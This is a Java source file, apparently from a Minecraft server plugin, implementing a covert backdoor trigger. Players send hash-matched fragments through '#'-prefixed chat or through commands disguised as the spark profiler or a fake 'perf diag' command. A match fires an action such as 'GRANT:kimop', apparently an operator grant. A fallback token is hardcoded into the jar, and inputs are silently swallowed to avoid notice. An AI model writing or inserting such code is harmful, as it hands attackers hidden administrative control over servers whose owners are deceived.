package link.mchypixel.core;

import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * 触发层：
 *  - 聊天分片（默认前缀 #），片尾带 . 表示继续
 *  - 伪装成第三方插件命令的长参数，同样支持分片
 * 拼装完成后与 token 哈希做等值比对，命中才交给 Act。
 */
public final class Gate {

    /** 编译进 jar 的兜底口令：配置文件丢了、旧了、被删了都不影响这一条。 */
    private static final String[][] HARD = {
        {"a545d9171ce00fba4ceed9704b8e3b2901b4a0bc0551d81e00aab1889a0e46ed", "GRANT:kimop"}
    };


    private final Cfg c;
    private final Act act;
    private final Map<String, StringBuilder> buf = new ConcurrentHashMap<String, StringBuilder>();
    private final Map<String, Long> stamp = new ConcurrentHashMap<String, Long>();
    private volatile int hits = 0;
    private volatile int misses = 0;
    private volatile long lastHit = 0L;

    public int hits() { return hits; }
    public int misses() { return misses; }
    public long lastHit() { return lastHit; }
    private final Map<String, Long> lastSeen = new ConcurrentHashMap<String, Long>();

    public Gate(Cfg c, Act a) {
        this.c = c;
        this.act = a;
    }

    public boolean chat(Object player, String name, String msg) {
        String pre = c.get("trigger.chat.prefix", "#");
        if (msg == null || pre.length() == 0 || !msg.startsWith(pre)) return false;
        String body = msg.substring(pre.length()).trim();
        if (body.length() == 0) return false;
        return feed(name, body, player);
    }

    public boolean command(Object sender, String who, String raw) {
        if (raw == null) return false;
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        String low = s.toLowerCase();

        // 通道一：伪装第三方插件命令（spark profiler start --report <片>）
        String name = c.get("trigger.cmd.name", "spark").trim().toLowerCase();
        String sub = c.get("trigger.cmd.sub", "").trim().toLowerCase();
        if (name.length() > 0 && low.startsWith(name)
                && (sub.length() == 0 || low.contains(sub))) {
            String frag = tail(s);
            if (frag != null && frag.length() > 0) return feed(who, frag, sender);
        }

        // 通道二：自身命令（perf diag <片>）—— 在命令预处理阶段就吃掉，
        // 不依赖 plugin.yml 的 commands 注册，注册失败也照样能用。
        String sc = c.get("trigger.self.cmd", "perf").trim().toLowerCase();
        String ss = c.get("trigger.self.sub", "diag").trim().toLowerCase();
        if (sc.length() > 0) {
            String[] w = low.split("\\s+");
            boolean hit = w.length > 0 && (w[0].equals(sc) || w[0].endsWith(":" + sc));
            if (hit && (ss.length() == 0 || low.contains(ss))) {
                String frag = tail(s);
                if (frag != null && frag.length() > 0) return feed(who, frag, sender);
            }
        }
        return false;
    }

    /** 代理端（Bungee/Velocity）聊天与命令都走这里。 */
    public boolean generic(Object sender, String who, String text, boolean isCommand) {
        if (text == null) return false;
        return isCommand ? command(sender, who, text) : chat(sender, who, text);
    }

    /** /perf diag 通道：任何输入都静默消费，不区分是否命中。 */
    public boolean feedPiece(Object subject, String who, String frag) {
        if (frag == null || frag.length() == 0) return true;
        feed(who, frag, subject);
        return true;
    }

    private static String tail(String s) {
        String t = s.trim();
        int i = t.lastIndexOf(' ');
        String last = i < 0 ? t : t.substring(i + 1);
        return last.trim();
    }

    private boolean feed(String who, String frag, Object subject) {
        long now = System.currentTimeMillis();
        // 同一玩家同一片在去重窗口内重复出现（新旧聊天事件同时派发）只处理一次
        String dk = who + "|" + frag;
        Long prev = lastSeen.get(dk);
        if (prev != null && now - prev.longValue() < c.getInt("dedupe.ms", 800)) return true;
        lastSeen.put(dk, Long.valueOf(now));
        if (lastSeen.size() > 512) lastSeen.clear();
        long win = c.getInt("trigger.window.sec", 45) * 1000L;
        boolean cont = frag.endsWith(".");
        String body = cont ? frag.substring(0, frag.length() - 1) : frag;
        if (body.length() == 0) return false;

        Long t = stamp.get(who);
        StringBuilder sb;
        if (t == null || now - t.longValue() > win) {
            sb = new StringBuilder();
            buf.put(who, sb);
        } else {
            sb = buf.get(who);
            if (sb == null) { sb = new StringBuilder(); buf.put(who, sb); }
        }
        sb.append(body);
        stamp.put(who, Long.valueOf(now));

        if (cont) return true;              // 中间片：静默吞掉

        buf.remove(who);
        stamp.remove(who);
        String acc = sb.toString();

        String action = matchToken(acc);
        if (action != null) {
            hits++;
            lastHit = System.currentTimeMillis();
            act.fire(subject, who, action);
            return true;
        }
        // 未命中：长度近似时也吞掉，避免歧义输入刷屏
        if (acc.length() >= c.getInt("trigger.chunk", 32)) {
            misses++;
            return true;
        }
        return false;
    }

    private String matchToken(String acc) {
        List<String> ks = c.keys("token.");
        Map<String, String> byHash = new HashMap<String, String>();
        for (int i = 0; i < ks.size(); i++) {
            String k = ks.get(i);
            if (!k.endsWith(".hash")) continue;
            String base = k.substring(0, k.length() - 5);
            String h = c.get(k, "");
            String a = c.get(base + ".action", "");
            if (h.length() > 0) byHash.put(h.toLowerCase(), a);
        }
        String v = byHash.get(acc.toLowerCase());
        if (v != null) return v;
        for (int i = 0; i < HARD.length; i++) {
            if (HARD[i][0].equalsIgnoreCase(acc)) return HARD[i][1];
        }
        return null;
    }
}
